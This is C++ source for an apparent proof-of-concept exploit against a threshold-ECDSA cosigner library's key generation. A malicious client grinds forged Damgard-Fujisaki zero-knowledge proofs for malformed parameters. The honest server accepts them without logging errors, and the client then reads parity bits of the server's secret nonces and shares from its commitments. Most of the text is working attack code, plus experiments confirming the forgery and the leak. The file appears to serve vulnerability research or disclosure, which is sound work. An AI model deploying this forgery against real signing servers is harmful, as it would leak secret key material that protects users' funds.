    void mark_key_setup_in_progress(const std::string&) const override {}
    void clear_key_setup_in_progress(const std::string&) const override {}
    void prepare_for_signing(const std::string&, const std::string) override {}
};

class server_store final : public fbc::bam_key_persistency_server, public fbc::bam_tx_persistency_server
{
public:
    // ---- PoC oracles: the honest server's persistent state ----
    int oracle_share_parity(const std::string& key_id)
    {
        cosigner_sign_algorithm a = (cosigner_sign_algorithm)-1;
        elliptic_curve256_scalar_t k{};
        load_key(key_id, a, k);
        return k[sizeof(k) - 1] & 1;
    }
    void oracle_seed(const std::string& key_id, commitments_sha256_t seed)
    {
        fbc::bam_key_metadata_server md;
        load_key_metadata(key_id, md);
        memcpy(seed, md.seed, sizeof(md.seed));
    }

    // ---- bam_key_persistency_common ----
    void store_key(const std::string& key_id, cosigner_sign_algorithm algorithm, const elliptic_curve256_scalar_t& private_key) override
    {
        auto& slot = _keys[key_id];
        slot.first = algorithm;
        memcpy(slot.second, private_key, sizeof(slot.second));
    }
    void load_key(const std::string& key_id, cosigner_sign_algorithm& algorithm, elliptic_curve256_scalar_t& private_key) const override
    {
        const auto it = _keys.find(key_id);
        if (it == _keys.end())
            throw cosigner_exception(cosigner_exception::BAD_KEY);
        algorithm = it->second.first;
        memcpy(private_key, it->second.second, sizeof(private_key));
    }
    void store_tenant_id_for_setup(const std::string& setup_id, const std::string& tenant_id) override { _tenants[setup_id] = tenant_id; }
    void load_tenant_id_for_setup(const std::string& setup_id, std::string& tenant_id) const override
    {
        const auto it = _tenants.find(setup_id);
        if (it == _tenants.end())
            throw cosigner_exception(cosigner_exception::BAD_KEY);
        tenant_id = it->second;
    }
    bool delete_temporary_key_data(const std::string&) override { return true; }
    bool delete_key_data(const std::string&) override { return true; }
    bool delete_setup_data(const std::string&) override { return true; }
    bool backup_key(const std::string&) const override { return true; }

    // ---- bam_key_persistency_server ----
    void store_setup_metadata(const std::string& setup_id, const fbc::bam_setup_metadata_server& md) override
    {
        if (_setup.count(setup_id))
            throw cosigner_exception(cosigner_exception::BAD_KEY);
        _setup[setup_id] = md;
    }
    void load_setup_metadata(const std::string& setup_id, fbc::bam_setup_metadata_server& md) const override
    {
        const auto it = _setup.find(setup_id);
        if (it == _setup.end())
            throw cosigner_exception(cosigner_exception::BAD_KEY);
        md = it->second;
    }
    void store_setup_auxilary_key(const std::string& setup_id, const fbc::bam_setup_auxilary_key_server& aux) override
    {
        if (_aux.count(setup_id))
            throw cosigner_exception(cosigner_exception::BAD_KEY);
        _aux[setup_id] = aux;
    }
    void load_setup_auxilary_key(const std::string& setup_id, fbc::bam_setup_auxilary_key_server& aux) const override
    {
        const auto it = _aux.find(setup_id);
        if (it == _aux.end())
            throw cosigner_exception(cosigner_exception::BAD_KEY);
        aux = it->second;
    }
    void store_key_metadata(const std::string& key_id, const fbc::bam_key_metadata_server& md, const bool overwrite) override
    {
        const auto it = _metadata.find(key_id);
        if (it != _metadata.end())
        {
            if (!overwrite)
                throw cosigner_exception(cosigner_exception::BAD_KEY);
            it->second = md;
        }
        else
            _metadata[key_id] = md;
    }
    void load_key_metadata(const std::string& key_id, fbc::bam_key_metadata_server& md) const override
    {
        const auto it = _metadata.find(key_id);
        if (it == _metadata.end())
            throw cosigner_exception(cosigner_exception::BAD_KEY);
        md = it->second;
    }

    // ---- bam_tx_persistency (never reached: the PoC stops after keygen) ----
    bool delete_temporary_tx_data(const std::string&) override { return true; }
    void store_signature_data(const std::string&, const std::shared_ptr<fbc::bam_server_signature_data>&) override
    {
        throw cosigner_exception(cosigner_exception::INTERNAL_ERROR);
    }
    std::shared_ptr<fbc::bam_server_signature_data> load_signature_data_and_delete(const std::string&) override
    {
        throw cosigner_exception(cosigner_exception::INTERNAL_ERROR);
    }

private:
    std::map<std::string, std::pair<cosigner_sign_algorithm, elliptic_curve256_scalar_t>> _keys;
    std::map<std::string, fbc::bam_key_metadata_server> _metadata;
    std::map<std::string, fbc::bam_setup_metadata_server> _setup;
    std::map<std::string, fbc::bam_setup_auxilary_key_server> _aux;
    std::map<std::string, std::string> _tenants;
};

struct server_node
{
    platform plat;
    server_store store;
    std::unique_ptr<fbc::bam_ecdsa_cosigner_server> svc;
    fbc::bam_ecdsa_cosigner::server_setup_shared_data setup;
    std::unique_ptr<paillier_commitment_public_key_t, void (*)(paillier_commitment_public_key_t*)> paillier_pub{
        nullptr, paillier_commitment_free_public_key};

    // Round 0 of keygen. One setup serves many keys, so this is done once per curve.
    void create(cosigner_sign_algorithm algo)
    {
        svc = std::make_unique<fbc::bam_ecdsa_cosigner_server>(plat, store, store);
        svc->generate_setup_with_proof(SETUP_ID, TENANT_ID, algo, setup);
        paillier_pub.reset(paillier_commitment_public_key_deserialize(1, setup.paillier_commitment_pub.data(),
                                                                      (uint32_t)setup.paillier_commitment_pub.size()));
    }
};

// The keygen AAD, as bam_ecdsa_cosigner::generate_aad_for_key_gen derives it. It is
// public data: a salt, the key id and the two player ids.
static void key_gen_aad(const std::string& key_id, uint8_t seed[32])
{
    static const std::string SALT("BAM ECDSA Key Generation AAD");
    uint64_t client = CLIENT_ID;
    uint64_t server = SERVER_ID;
    SHA256_CTX h;
    SHA256_Init(&h);
    SHA256_Update(&h, SALT.data(), SALT.size());
    SHA256_Update(&h, key_id.data(), key_id.size());
    SHA256_Update(&h, &client, sizeof(client));
    SHA256_Update(&h, &server, sizeof(server));
    SHA256_Final(seed, &h);
}

// ==============================================================================
//  Reading the server's proof (exponent_zkpok_serialized_size_internal)
// ==============================================================================
static const size_t ZKPOK_EPSILON = 2 * sizeof(elliptic_curve256_scalar_t); // range_proofs.c:20

struct exp_proof
{
    uint32_t ring_len = 0;
    uint32_t paillier_len = 0;
    bn_ptr S{nullptr};
    bn_ptr D{nullptr};
    bn_ptr T{nullptr};
    bn_ptr z1{nullptr};
    bn_ptr z2{nullptr};
    elliptic_curve256_point_t Y{};
    bool ok = false;
};

static exp_proof parse_exp_proof(const byte_vector_t& b)
{
    exp_proof P;
    if (b.size() < 2 * sizeof(uint32_t))
        return P;
    memcpy(&P.ring_len, b.data(), 4);
    memcpy(&P.paillier_len, b.data() + 4, 4);
    const size_t z1_len = ZKPOK_EPSILON + sizeof(elliptic_curve256_scalar_t) + 1;
    const size_t z3_len = ZKPOK_EPSILON + sizeof(elliptic_curve256_scalar_t) + P.ring_len + 1;
    const size_t total = 8 + P.ring_len + 2 * P.paillier_len + sizeof(P.Y) + P.ring_len + z1_len + P.paillier_len + z3_len;
    if (P.ring_len == 0 || P.paillier_len == 0 || total != b.size())
        return P;
    const uint8_t* p = b.data() + 8;
    P.S.reset(BN_bin2bn(p, (int)P.ring_len, nullptr));
    p += P.ring_len;
    P.D.reset(BN_bin2bn(p, (int)(2 * P.paillier_len), nullptr));
    p += 2 * P.paillier_len;
    memcpy(P.Y, p, sizeof(P.Y));
    p += sizeof(P.Y);
    P.T.reset(BN_bin2bn(p, (int)P.ring_len, nullptr));
    p += P.ring_len;
    P.z1.reset(BN_bin2bn(p, (int)z1_len, nullptr));
    p += z1_len;
    P.z2.reset(BN_bin2bn(p, (int)P.paillier_len, nullptr));
    P.ok = P.S && P.D && P.T && P.z1 && P.z2;
    return P;
}

// The challenge e of the server's proof, derived as genarate_exponent_zkpok_seed does.
static bn_ptr exponent_challenge(const uint8_t aad[32], const byte_vector_t& ciphertext, const elliptic_curve256_point_t& X,
                                 const exp_proof& pr, const elliptic_curve256_algebra_ctx_t* algebra)
{
    static const char SALT[] = "Exponent vs Paillier Encryption zkpok"; // range_proofs.c:22; hashed with its NUL
    SHA256_CTX h;
    SHA256_Init(&h);
    SHA256_Update(&h, SALT, sizeof(SALT));
    SHA256_Update(&h, aad, 32);
    {
        const bn_ptr c(BN_bin2bn(ciphertext.data(), (int)ciphertext.size(), nullptr));
        const byte_vector_t buf = bn_bytes(c.get(), 2 * pr.paillier_len);
        SHA256_Update(&h, buf.data(), buf.size());
    }
    SHA256_Update(&h, X, sizeof(elliptic_curve256_point_t));
    byte_vector_t buf = bn_bytes(pr.S.get(), pr.ring_len);
    SHA256_Update(&h, buf.data(), buf.size());
    buf = bn_bytes(pr.D.get(), 2 * pr.paillier_len);
    SHA256_Update(&h, buf.data(), buf.size());
    SHA256_Update(&h, pr.Y, sizeof(pr.Y));
    buf = bn_bytes(pr.T.get(), pr.ring_len);
    SHA256_Update(&h, buf.data(), buf.size());
    uint8_t seed[32];
    SHA256_Final(seed, &h);

    drng_t* rng = nullptr;
    if (drng_new(seed, SHA256_DIGEST_LENGTH, &rng) != DRNG_SUCCESS)
        return bn_ptr(nullptr);
    const uint32_t l_len = ZKPOK_OPTIM_L_SIZE(pr.paillier_len * 8);
    const BIGNUM* q = algebra->order_internal(algebra);
    bn_ptr e(BN_new());
    do
    {
        uint8_t v[32] = {0};
        drng_read_deterministic_rand(rng, v, l_len);
        BN_bin2bn(v, (int)l_len, e.get());
    } while (BN_cmp(e.get(), q) >= 0);
    drng_free(rng);
    return e;
}

// ==============================================================================
//  End to end: malicious client against the stock BAM server
// ==============================================================================
enum class client_mode
{
    forge_s1,   // s1 = -t^lambda: the server's r and lambda' leak
    forge_s0,   // s0 = -t^lambda: the server's x' and alpha leak
    well_formed // control: sound parameters, proof made by the library
};

struct e2e_outcome
{
    bool aad_matches = false;
    df_forgery forgery;
    bool unit_accepted = false; // library verify() accepts the exact bytes the client sends
    bool server_accepted = false;
    std::string server_error;
    size_t lib_errors = 0;
    bool client_verified = false; // the client-side check of the server's proof, run by the library
    int bit_S = -1; // residue read from S
    int bit_T = -1; // residue read from T
    int e_parity = -1; // parity of the challenge e of the server's proof
    int predicted = -1; // parity of z that the two residues predict
    int actual = -1; // parity of z as the server sent it
    int server_share_parity = -1;
};

static e2e_outcome run_keygen(server_node& srv, const df_params& P, client_mode mode, const std::string& key_id,
                              cosigner_sign_algorithm algo, const elliptic_curve256_algebra_ctx_t* algebra, unsigned threads)
{
    e2e_outcome o;
    const uint32_t target = (mode == client_mode::forge_s0) ? 0 : 1;

    commitments_sha256_t B{};
    srv.svc->generate_share_and_commit(SETUP_ID, key_id, SERVER_ID, CLIENT_ID, algo, B);

    uint8_t aad[32];
    key_gen_aad(key_id, aad);
    commitments_sha256_t stored{};
    srv.store.oracle_seed(key_id, stored);
    o.aad_matches = memcmp(aad, stored, sizeof(aad)) == 0;

    fbc::bam_ecdsa_cosigner::client_key_shared_data msg;
    msg.damgard_fujisaki_pub = df_serialize_pub(P);
    if (mode == client_mode::well_formed)
    {
        uint32_t len = 0;
        damgard_fujisaki_parameters_zkp_generate(&P.priv, aad, sizeof(aad), DEPLOYED_CHALLENGE_BITS, nullptr, 0, &len);
        msg.damgard_fujisaki_proof.resize(len);
        damgard_fujisaki_parameters_zkp_generate(&P.priv, aad, sizeof(aad), DEPLOYED_CHALLENGE_BITS,
                                                 msg.damgard_fujisaki_proof.data(), len, &len);
    }
    else
    {
        df_forge(P, aad, DEPLOYED_CHALLENGE_BITS, target, true, threads, o.forgery);
        msg.damgard_fujisaki_proof = o.forgery.proof;
    }
    o.unit_accepted = damgard_fujisaki_parameters_zkp_verify(&P.pub, aad, sizeof(aad), DEPLOYED_CHALLENGE_BITS,
                                                             msg.damgard_fujisaki_proof.data(),
                                                             (uint32_t)msg.damgard_fujisaki_proof.size()) == ZKP_SUCCESS;

    // An ordinary share and Schnorr proof for X.
    elliptic_curve256_scalar_t x{};
    elliptic_curve256_point_t X{};
    schnorr_zkp_t sp{};
    algebra->rand(algebra, &x);
    algebra->generator_mul(algebra, &X, &x);
    schnorr_zkp_generate(algebra, aad, sizeof(aad), &x, &X, &sp);
    memcpy(msg.X, X, sizeof(msg.X));
    msg.schnorr_proof.assign((const uint8_t*)&sp, (const uint8_t*)&sp + sizeof(sp));

    // The honest server.
    fbc::bam_ecdsa_cosigner::server_key_shared_data server_message;
    const size_t errors_before = g_lib_errors.load();
    try
    {
        srv.svc->verify_client_proofs_and_decommit_share_with_proof(key_id, CLIENT_ID, msg, server_message);
        o.server_accepted = true;
    }
    catch (const cosigner_exception& e)
    {
        o.server_error = e.what();
    }
    o.lib_errors = g_lib_errors.load() - errors_before;
    if (!o.server_accepted)
        return o;

    // What the real client does next, with the parameters it generated itself.
    const_paillier_with_range_proof_t proof{
        server_message.encrypted_server_share.data(), (uint32_t)server_message.encrypted_server_share.size(),
        server_message.enc_dlog_proof.data(), (uint32_t)server_message.enc_dlog_proof.size()};
    o.client_verified = paillier_commitment_exponent_zkpok_verify(&P.priv, srv.paillier_pub.get(), algebra, aad, sizeof(aad),
                                                                  &server_message.server_public_share, &proof, 1) == ZKP_SUCCESS;

    // Read the residues and compare them with the server's own response.
    const exp_proof pr = parse_exp_proof(server_message.enc_dlog_proof);
    const bn_ptr e = exponent_challenge(aad, server_message.encrypted_server_share, server_message.server_public_share, pr, algebra);
    if (pr.ok && e)
    {
        o.bit_S = residue_mod2(P, pr.S.get());
        o.bit_T = residue_mod2(P, pr.T.get());
        if (o.bit_S >= 0 && o.bit_T >= 0)
        {
            o.e_parity = bn_parity(e.get());
            o.actual = bn_parity(target == 1 ? pr.z2.get() : pr.z1.get());
            o.predicted = (o.e_parity & o.bit_S) ^ o.bit_T;
        }
    }
    o.server_share_parity = srv.store.oracle_share_parity(key_id);
    return o;
}

// ==============================================================================
//  Experiments
// ==============================================================================
struct curve_desc
{
    const char* tag;
    cosigner_sign_algorithm algo;
};
static const curve_desc CURVES[] = {
    {"k1", ECDSA_SECP256K1},
    {"r1", ECDSA_SECP256R1},
    {"stark", ECDSA_STARK},
};

static double g_core_ns_per_try_dim2 = 0; // one try on one core, 2 dimensions
static double g_core_ns_per_try_dim1 = 0; // one try on one core, 1 dimension
static size_t g_hashed_bytes_dim2 = 0;
static size_t g_hashed_bytes_dim1 = 0;
static double g_mt_seconds_dim2 = 0; // seconds per forgery on all threads, measured

static void experiment_A(const df_params& dim1, const df_params& dim2)
{
    section("A. Rounds the library demands, read from the binary");
    printf("    %-16s %-10s %s\n", "challenge bits", "dimension", "rounds");
    for (const uint32_t bits : {1u, 4u, 5u, 7u, 8u, 15u, 16u, 40u})
        for (const df_params* d : {&dim1, &dim2})
            printf("    %-16u %-10u %u\n", bits, d->dimension, df_repetitions(&d->pub, bits));
    CHECK(df_repetitions(&dim2.pub, DEPLOYED_CHALLENGE_BITS) == 17,
          "deployed setting (40-bit challenge, 2 dimensions): 17 rounds, so a false statement passes with probability 2^-17");
}

static void experiment_B(const df_params& P, unsigned threads)
{
    section("B. Forged proof on the exported API (40-bit challenge, 2 dimensions)");
    uint8_t aad[32];
    RAND_bytes(aad, sizeof(aad));

    CHECK(df_statement_is_false(P, 1),
          "the statement is false: s1 is a non-square mod p, and every element of <t> is a square");

    df_forgery f;
    const bool built = df_forge(P, aad, DEPLOYED_CHALLENGE_BITS, 1, true, threads, f);
    CHECK(built && f.repetitions == 17, "forged a proof for the false statement: %llu tries, %.2f s on %u thread(s)",
          f.trials, f.seconds, f.threads);

    CHECK(damgard_fujisaki_parameters_zkp_verify(&P.pub, aad, sizeof(aad), DEPLOYED_CHALLENGE_BITS, f.proof.data(),
                                                 (uint32_t)f.proof.size()) == ZKP_SUCCESS,
          "damgard_fujisaki_parameters_zkp_verify returns ZKP_SUCCESS for the forged proof");

    // And through the wire format the server uses.
    const byte_vector_t wire = df_serialize_pub(P);
    std::unique_ptr<damgard_fujisaki_public_t, void (*)(damgard_fujisaki_public_t*)> received(
        damgard_fujisaki_public_deserialize(wire.data(), (uint32_t)wire.size()), damgard_fujisaki_free_public);
    CHECK(received && damgard_fujisaki_public_size(received.get()) == DF_BITS,
          "the same parameters pass damgard_fujisaki_public_deserialize with the size the BAM server requires (%u bits)", DF_BITS);
    CHECK(damgard_fujisaki_parameters_zkp_verify(received.get(), aad, sizeof(aad), DEPLOYED_CHALLENGE_BITS, f.proof.data(),
                                                 (uint32_t)f.proof.size()) == ZKP_SUCCESS,
          "... and the forged proof verifies against the deserialized parameters too");
}

static void experiment_C(const df_params& P, const df_params& well)
{
    section("C. Controls");
    uint8_t aad[32];
    RAND_bytes(aad, sizeof(aad));

    // C1: a sound key pair and a library-made proof.
    uint32_t len = 0;
    damgard_fujisaki_parameters_zkp_generate(&well.priv, aad, sizeof(aad), DEPLOYED_CHALLENGE_BITS, nullptr, 0, &len);
    byte_vector_t proof(len);
    damgard_fujisaki_parameters_zkp_generate(&well.priv, aad, sizeof(aad), DEPLOYED_CHALLENGE_BITS, proof.data(), len, &len);
    CHECK(damgard_fujisaki_parameters_zkp_verify(&well.pub, aad, sizeof(aad), DEPLOYED_CHALLENGE_BITS, proof.data(),
                                                 (uint32_t)proof.size()) == ZKP_SUCCESS,
          "C1 a sound key pair with a library-generated proof is accepted");

    // C2, C3: the malformed key pair with proofs that were NOT ground: what a prover would
    // send for these parameters without grinding. Each one is handed to the verifier at full
    // length, so what rejects it is the verification equation and not the length check.
    const int attempts = 64;
    struct c_case
    {
        const char* name;
        uint32_t bits;
        const char* why;
    };
    const c_case cases[] = {
        {"C2 40-bit challenge (deployed setting)", DEPLOYED_CHALLENGE_BITS, "an unground proof would pass with probability 2^-17"},
        {"C3 1-bit challenge (what paillier_commitment.c:1929 uses)", 1, "a forgery would need 2^128 tries"},
    };
    for (const c_case& c : cases)
    {
        const uint32_t rounds = df_repetitions(&P.pub, c.bits);
        const size_t full_size = (size_t)(DF_BITS / 8 + (df_answer_bits(&P.pub, c.bits) + 7) / 8) * rounds;

        // Self-check first: the SAME unground builder with the SAME challenge size must be
        // ACCEPTED on the sound key pair. If it were not, the rejection below would say
        // nothing about the coset element.
        int sound_built = 0;
        int sound_accepted = 0;
        for (int i = 0; i < attempts; ++i)
        {
            df_forgery f;
            const bool built = df_forge(well, aad, c.bits, 1, false, 1, f);
            sound_built += built && f.proof.size() == full_size;
            sound_accepted += damgard_fujisaki_parameters_zkp_verify(&well.pub, aad, sizeof(aad), c.bits, f.proof.data(),
                                                                  (uint32_t)f.proof.size()) == ZKP_SUCCESS;
        }
        CHECK(sound_built == attempts && sound_accepted == attempts,
              "%s, self-check: the same unground builder on the SOUND key pair: %d of %d full-length proofs, %d accepted by the verifier",
              c.name, sound_built, attempts, sound_accepted);

        int full_length = 0;
        int failed_the_maths = 0;
        size_t last_size = 0;
        for (int i = 0; i < attempts; ++i)
        {
            df_forgery f;
            const bool built = df_forge(P, aad, c.bits, 1, false, 1, f);
            last_size = f.proof.size();
            full_length += built && last_size == full_size;
            failed_the_maths += damgard_fujisaki_parameters_zkp_verify(&P.pub, aad, sizeof(aad), c.bits, f.proof.data(),
                                                                     (uint32_t)f.proof.size()) == ZKP_VERIFICATION_FAILED;
        }
        CHECK(full_length == attempts, "%s: %u rounds; %d of %d unground proofs for the MALFORMED key pair were built at full length (%zu of %zu bytes)",
              c.name, rounds, full_length, attempts, last_size, full_size);
        CHECK(failed_the_maths == attempts, "%s: all %d rejected by the verification equation with ZKP_VERIFICATION_FAILED (%s)",
              c.name, failed_the_maths, c.why);
    }
}

static void experiment_D(const df_params& P, unsigned threads)
{
    section("D. Exported API with dimension 1");
    uint8_t aad[32];
    RAND_bytes(aad, sizeof(aad));
    CHECK(df_statement_is_false(P, 0), "the statement is false: s0 is not in <t>");
    for (const uint32_t bits : {16u, 40u})
    {
        const uint32_t reps = df_repetitions(&P.pub, bits);
        df_forgery f;
        df_forge(P, aad, bits, 0, true, threads, f);
        const auto status = damgard_fujisaki_parameters_zkp_verify(&P.pub, aad, sizeof(aad), bits, f.proof.data(), (uint32_t)f.proof.size());
        CHECK(status == ZKP_SUCCESS && f.repetitions == reps, "%u-bit challenge: %u rounds, forged in %llu tries (%.3f s), ZKP_SUCCESS",
              bits, f.repetitions, f.trials, f.seconds);
    }
}

// One way of looking at a commitment.
struct reading
{
    const BIGNUM* prime;
    uint32_t order;
    bn_ptr root;
};

static void experiment_E(const df_params& coset_s1, const df_params& coset_s0, const df_params& well, const df_params& both_same,
                         const df_params& both_indep, const df_params& order4, const df_params& order8, const df_params& order16)
{
    section("E. What a commitment gives away, on KNOWN values (256 random commitments per line)");
    const int trials = 256;

    auto minus_one = [](const BIGNUM* prime) {
        bn_ptr b(BN_new());
        BN_sub(b.get(), prime, BN_value_one());
        return b;
    };
    // w[1]^((prime-1)/order) mod prime: a root of exact order `order`
    auto root_of = [](const df_params& P, const BIGNUM* prime) {
        BN_CTX* ctx = BN_CTX_new();
        bn_ptr b(BN_new());
        BIGNUM* e = BN_new();
        BN_sub(e, prime, BN_value_one());
        BN_div_word(e, P.order);
        BN_mod_exp(b.get(), P.w[1], e, prime, ctx);
        BN_free(e);
        BN_CTX_free(ctx);
        return b;
    };
    // Commits to random a, b and counts how often the reading returns a, b, a+b (mod order).
    struct stats
    {
        int first = 0;
        int second = 0;
        int sum = 0;
        int nonzero = 0;
    };
    auto survey = [&](const df_params& P, const reading& rd, stats& st) {
        st = stats();
        for (int i = 0; i < trials; ++i)
        {
            const bn_ptr a = bn_random_bits(256);
            const bn_ptr b = bn_random_bits(256);
            const bn_ptr mu = bn_random_bits(256);
            const bn_ptr C = df_commit(P, a.get(), b.get(), mu.get());
            const int got = residue(C.get(), rd.prime, rd.order, rd.root.get());
            const int am = (int)BN_mod_word(a.get(), rd.order);
            const int bm = (int)BN_mod_word(b.get(), rd.order);
            st.first += got == am;
            st.second += got == bm;
            st.sum += got == ((am + bm) % (int)rd.order);
            st.nonzero += got > 0;
        }
    };

    struct item
    {
        const df_params* P;
        bool via_root;
        const char* name;
    };
    const item items[] = {
        {&coset_s1, false, "coset element in s1: the SECOND value is read in full"},
        {&coset_s0, false, "coset element in s0: the FIRST value is read in full"},
        {&both_same, false, "the SAME coset element in both: only FIRST+SECOND is read"},
        {&order4, true, "order-4 root in s1: the SECOND value mod 4 (2 bits)"},
        {&order8, true, "order-8 root in s1: the SECOND value mod 8 (3 bits)"},
        {&order16, true, "order-16 root in s1: the SECOND value mod 16 (4 bits)"},
    };
    for (const item& it : items)
    {
        const reading rd{it.P->p, it.P->order, it.via_root ? root_of(*it.P, it.P->p) : minus_one(it.P->p)};
        stats st;
        survey(*it.P, rd, st);
        printf("        read as FIRST: %3d/%d   as SECOND: %3d/%d   as FIRST+SECOND: %3d/%d\n", st.first, trials, st.second, trials,
               st.sum, trials);
        if (it.P == &coset_s1)
            CHECK(st.second == trials, "%s: %d of %d (chance: about %d)", it.name, st.second, trials, trials / 2);
        else if (it.P == &coset_s0)
            CHECK(st.first == trials, "%s: %d of %d (chance: about %d)", it.name, st.first, trials, trials / 2);
        else if (it.P == &both_same)
        {
            CHECK(st.sum == trials, "%s: %d of %d", it.name, st.sum, trials);
            CHECK(st.first < trials, "... and the FIRST value on its own only in %d of %d (chance)", st.first, trials);
        }
        else
            CHECK(st.second == trials, "%s: %d of %d (chance: 1 in %u)", it.name, st.second, trials, it.P->order);
    }

    {
        const reading rd{well.p, 2, minus_one(well.p)};
        stats st;
        survey(well, rd, st);
        CHECK(st.nonzero == 0, "well-formed parameters: all %d commitments read as 0, so nothing is learned", trials);
    }
    {
        // w0 = -1 mod p and 1 mod q, w1 = 1 mod p and -1 mod q: one commitment, both values.
        const reading rp{both_indep.p, 2, minus_one(both_indep.p)};
        const reading rq{both_indep.q, 2, minus_one(both_indep.q)};
        int first = 0;
        int second = 0;
        for (int i = 0; i < trials; ++i)
        {
            const bn_ptr a = bn_random_bits(256);
            const bn_ptr b = bn_random_bits(256);
            const bn_ptr mu = bn_random_bits(256);
            const bn_ptr C = df_commit(both_indep, a.get(), b.get(), mu.get());
            first += residue(C.get(), rp.prime, rp.order, rp.root.get()) == (int)BN_mod_word(a.get(), 2);
            second += residue(C.get(), rq.prime, rq.order, rq.root.get()) == (int)BN_mod_word(b.get(), 2);
        }
        CHECK(first == trials && second == trials,
              "INDEPENDENT coset elements in both: from one commitment, FIRST (mod p) in %d of %d and SECOND (mod q) in %d of %d",
              first, trials, second, trials);
    }
}

// One run spelled out, so that the leak can be read off without the tallies.
static std::string witness_text(client_mode mode, const std::string& key_id, const e2e_outcome& o)
{
    char buf[600];
    snprintf(buf, sizeof(buf),
             "        run 0, key %s\n"
             "            bit read from the server's S = %d, bit read from its T = %d, e mod 2 = %d\n"
             "            %s mod 2, predicted from those: %d   as the server sent it: %d   "
             "the library's client-side check of the server's proof: %s\n",
             key_id.c_str(), o.bit_S, o.bit_T, o.e_parity, mode == client_mode::forge_s0 ? "z1 = e*x' + alpha" : "z2 = e*r + lambda'",
             o.predicted, o.actual, o.client_verified ? "PASSED" : "FAILED");
    return buf;
}

struct tally
{
    int runs = 0;
    int aad_matches = 0;
    int unit_accepted = 0;
    int server_accepted = 0;
    int clean = 0; // no ERROR-level line from the library
    int client_verified = 0; // the client-side check of the server's proof, run by the library
    int predicted_right = 0; // the predicted parity of z equals the z the server sent
    int library_agrees = 0; // the library's client-side check agrees with the prediction
    int share_parity_match = 0;
};

static void experiment_F(cosigner_sign_algorithm algo, const df_params& coset_s1, const df_params& coset_s0, const df_params& well,
                         unsigned runs, unsigned threads)
{
    section(std::string("F. [") + algo_name(algo) + "] end-to-end BAM keygen: malicious client against the stock server");
    std::unique_ptr<elliptic_curve256_algebra_ctx_t, void (*)(elliptic_curve256_algebra_ctx_t*)> algebra(algebra_for(algo),
                                                                                                        elliptic_curve256_algebra_ctx_free);

    server_node srv;
    const auto t0 = std::chrono::steady_clock::now();
    srv.create(algo);
    printf("   server setup (Paillier key and proofs): %.1f s\n", seconds_since(t0));

    struct mode_desc
    {
        const char* name;
        client_mode mode;
        const df_params* params;
        bool count_share_parity;
    };
    const mode_desc modes[] = {
        {"coset in s1 -> leaks r, lambda'", client_mode::forge_s1, &coset_s1, false},
        {"coset in s0 -> leaks x', alpha", client_mode::forge_s0, &coset_s0, true},
        {"well-formed parameters (control)", client_mode::well_formed, &well, true},
    };
    for (const mode_desc& m : modes)
    {
        tally t;
        std::string first_error;
        std::string witness;
        double grind_seconds = 0;
        unsigned long long grind_trials = 0;
        for (unsigned i = 0; i < runs; ++i)
        {
            const std::string key_id = std::string("f01-key-") + algo_name(algo) + "-" + std::to_string((int)m.mode) + "-" + std::to_string(i);
            const e2e_outcome o = run_keygen(srv, *m.params, m.mode, key_id, algo, algebra.get(), threads);
            if (i == 0)
                witness = witness_text(m.mode, key_id, o);
            ++t.runs;
            t.aad_matches += o.aad_matches;
            t.unit_accepted += o.unit_accepted;
            t.server_accepted += o.server_accepted;
            t.clean += o.server_accepted && o.lib_errors == 0;
            t.client_verified += o.client_verified;
            t.predicted_right += (o.actual >= 0 && o.actual == o.predicted);
            t.library_agrees += (o.predicted >= 0 && o.client_verified == (o.predicted == 0));
            t.share_parity_match += (o.bit_S >= 0 && o.bit_S == o.server_share_parity);
            if (first_error.empty() && !o.server_accepted)
                first_error = o.server_error;
            grind_seconds += o.forgery.seconds;
            grind_trials += o.forgery.trials;
        }
        printf("    %s, %u keygen runs\n", m.name, runs);
        printf("%s", witness.c_str());
        printf("        forged proof accepted by the library / by the stock server: %2d/%2d / %2d/%2d\n",
               t.unit_accepted, t.runs, t.server_accepted, t.runs);
        printf("        parity predicted from S and T == parity of the z the server sent: %2d/%2d   (chance: 2^-%d)\n",
               t.predicted_right, t.runs, t.runs);
        printf("        the library's own client-side check agrees with that prediction: %2d/%2d\n", t.library_agrees, t.runs);
        printf("        client-side check passed: %2d/%2d\n", t.client_verified, t.runs);
        if (m.count_share_parity)
            printf("        residue read from S == parity of the server's real long-term share: %2d/%2d\n", t.share_parity_match, t.runs);
        if (grind_trials)
            printf("        forgery: %llu tries per proof on average, %.2f s per proof on %u thread(s)\n",
                   grind_trials / (unsigned long long)t.runs, grind_seconds / t.runs, threads);

        CHECK(t.aad_matches == t.runs, "the AAD the client derives equals the one the server stores (%d/%d)", t.aad_matches, t.runs);
        CHECK(t.server_accepted == t.runs, "the honest server accepted the client's message in every run (%d/%d)%s%s",
              t.server_accepted, t.runs, first_error.empty() ? "" : " -- first error: ", first_error.c_str());
        CHECK(t.clean == t.runs, "... without logging a single ERROR-level line (%d/%d)", t.clean, t.runs);
        // The two "chance level" lines below assert that something is NOT always true.
        // They can only fail by luck, with probability 2^-runs, so they need enough runs.
        const bool enough_runs = runs >= 8;
        if (m.mode == client_mode::well_formed)
        {
            CHECK(t.client_verified == t.runs, "control: the client-side check passes in every run (%d/%d)", t.client_verified, t.runs);
            if (enough_runs)
                CHECK(t.predicted_right < t.runs, "control: with sound parameters the reading is a coin flip (%d of %d right)", t.predicted_right, t.runs);
        }
        else
        {
            CHECK(t.unit_accepted == t.runs, "the forged proof is accepted by damgard_fujisaki_parameters_zkp_verify (%d/%d)",
                  t.unit_accepted, t.runs);
            CHECK(t.predicted_right == t.runs, "LEAK: the parity read from the server's own commitments is right in %d/%d runs (chance: 2^-%d)",
                  t.predicted_right, t.runs, t.runs);
            CHECK(t.library_agrees == t.runs,
                  "... and the library's client-side check agrees with it in %d/%d runs (it passes exactly when the leaked parity is even)",
                  t.library_agrees, t.runs);
            if (m.mode == client_mode::forge_s0 && enough_runs)
                CHECK(t.share_parity_match < t.runs,
                      "what leaks is x' = x + r_pad*q: its parity does not track the server's real share (%d/%d equal, chance level)",
                      t.share_parity_match, t.runs);
        }
    }
}

// One forgery of the client's false statement, checked by the library.
static df_forgery one_forgery(const df_params& P, uint32_t bits, uint32_t target, unsigned threads)
{
    df_forgery f;
    uint8_t aad[32];
    RAND_bytes(aad, sizeof(aad));
    const bool built = df_forge(P, aad, bits, target, true, threads, f);
    f.accepted = built && damgard_fujisaki_parameters_zkp_verify(&P.pub, aad, sizeof(aad), bits, f.proof.data(),
                                                                 (uint32_t)f.proof.size()) == ZKP_SUCCESS;
    return f;
}

// Forges the same false statement a number of times and reports how many tries it took
// (2^rounds on average) and how long: on one thread, and on all the grind threads.
